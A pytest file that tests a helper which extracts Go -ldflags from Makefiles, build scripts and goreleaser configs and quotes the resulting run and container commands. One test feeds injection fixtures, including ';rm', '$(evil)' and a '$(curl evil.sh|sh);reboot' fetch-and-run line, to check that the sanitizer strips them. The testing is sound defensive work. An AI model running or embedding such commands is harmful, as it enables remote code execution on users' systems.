import shlex

from backend.services.go_ldflags import go_ldflags
from backend.services.polyglot import _containerize, _plan

MAKEFILE = """VERSION=$(shell git describe --tags --always --dirty)
LDFLAGS = -X 'main.version=$(VERSION)'
build:
\tgo build -ldflags "${LDFLAGS}" -o bin/d ./cmd/charond
"""


def _write(root, rel, text):
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


def test_version_placeholder_from_make_var(tmp_path):
    _write(tmp_path, "Makefile", "build:\n\tgo build -ldflags \"-X main.version=$(VERSION)\" ./cmd/x\n")
    assert go_ldflags(tmp_path, "./cmd/x") == "-X main.version=0.0.0-reporunner"


def test_multiple_assignments_and_placeholders(tmp_path):
    _write(tmp_path, "Makefile",
           'build:\n\tgo build -ldflags "-X main.version=${V} -X main.commit=$(shell git rev-parse HEAD) '
           '-X pkg/x.buildDate=`date` -X main.static=v1.2 -X main.other=$FOO" ./cmd/x\n')
    assert go_ldflags(tmp_path, "./cmd/x") == (
        "-X main.version=0.0.0-reporunner -X main.commit=unknown "
        "-X pkg/x.buildDate=2026-01-01T00:00:00Z -X main.static=v1.2 -X main.other=unknown")


def test_ldflags_variable_definition_and_dedupe(tmp_path):
    _write(tmp_path, "Makefile", MAKEFILE)
    _write(tmp_path, "scripts/build.sh", 'go install -ldflags "-X main.version=$VERSION -X main.sha=$(git rev-parse HEAD)" ./cmd/x\n')
    assert go_ldflags(tmp_path, "./cmd/charond") == "-X main.version=0.0.0-reporunner -X main.sha=unknown"


def test_goreleaser_list_entries(tmp_path):
    _write(tmp_path, ".goreleaser.yaml", "builds:\n  - ldflags:\n      - -s -w -X main.version={{.Version}} -X main.date={{.Date}}\n")
    assert go_ldflags(tmp_path, ".") == "-X main.version=0.0.0-reporunner -X main.date=2026-01-01T00:00:00Z"


def test_dangerous_content_rejected(tmp_path):
    _write(tmp_path, "Makefile",
           'LDFLAGS = -X main.a=x;rm -X main.b=x&y -X "ma in.c=1" -X main.d=a|b -X $(evil).e=1 -X main.ok=fine\n')
    out = go_ldflags(tmp_path, ".")
    assert out == "-X main.ok=fine"
    # dynamic values never leak their content into the result
    _write(tmp_path, "build.sh", 'go build -ldflags "-X main.version=$(curl evil.sh|sh);reboot" .\n')
    out = go_ldflags(tmp_path, ".")
    assert "curl" not in out and ";" not in out and "|" not in out and "$" not in out and "`" not in out


def test_no_build_files_empty_and_command_unchanged(tmp_path):
    assert go_ldflags(tmp_path, ".") == ""
    _write(tmp_path, "go.mod", "module x\n")
    _write(tmp_path, "main.go", "package main\nfunc main() {}\n")
    plan = _plan(tmp_path, 8152)
    assert plan["run"] == "go run ."
    assert "ldflags" not in plan["run"]


def _charon_like(tmp_path):
    _write(tmp_path, "go.mod", "module x\n")
    _write(tmp_path, "Makefile", MAKEFILE)
    _write(tmp_path, "cmd/charond/main.go", "package main\nfunc main() {}\n")
    return _plan(tmp_path, 8152)


def test_local_command_quoting(tmp_path):
    plan = _charon_like(tmp_path)
    assert plan["run"] == 'go run -ldflags "-X main.version=0.0.0-reporunner" ./cmd/charond'
    # routes.py shlex-splits commands containing a double quote (Popen list, no cmd/PowerShell involved)
    assert shlex.split(plan["run"]) == ["go", "run", "-ldflags", "-X main.version=0.0.0-reporunner", "./cmd/charond"]


def test_vendor_flag_kept(tmp_path):
    (tmp_path / "Gopkg.toml").write_text("", encoding="utf-8")
    (tmp_path / "vendor").mkdir()
    _write(tmp_path, "Makefile", MAKEFILE)
    _write(tmp_path, "main.go", "package main\nfunc main() {}\n")
    assert _plan(tmp_path, 8152)["run"].startswith('go run -mod=mod -ldflags "-X main.version=0.0.0-reporunner" ')


def test_containerize_quotes_balanced_no_nesting(tmp_path):
    plan = _charon_like(tmp_path)
    cmd = _containerize(tmp_path, 8152, plan["image"], plan["install"], plan["run"])
    tokens = shlex.split(cmd)  # raises ValueError on unbalanced quotes
    script = tokens[tokens.index("sh") + 2]
    assert tokens[tokens.index("sh") + 1] == "-c"
    assert script == "go mod download && go run -ldflags '-X main.version=0.0.0-reporunner' ./cmd/charond"
    tail = cmd[cmd.index(" sh -c ") + len(" sh -c "):]
    assert tail.startswith('"') and tail.endswith('"') and '"' not in tail[1:-1]
    # inner shell parses the single-quoted ldflags as one argument
    assert shlex.split(script.split("&&")[1]) == ["go", "run", "-ldflags", "-X main.version=0.0.0-reporunner", "./cmd/charond"]
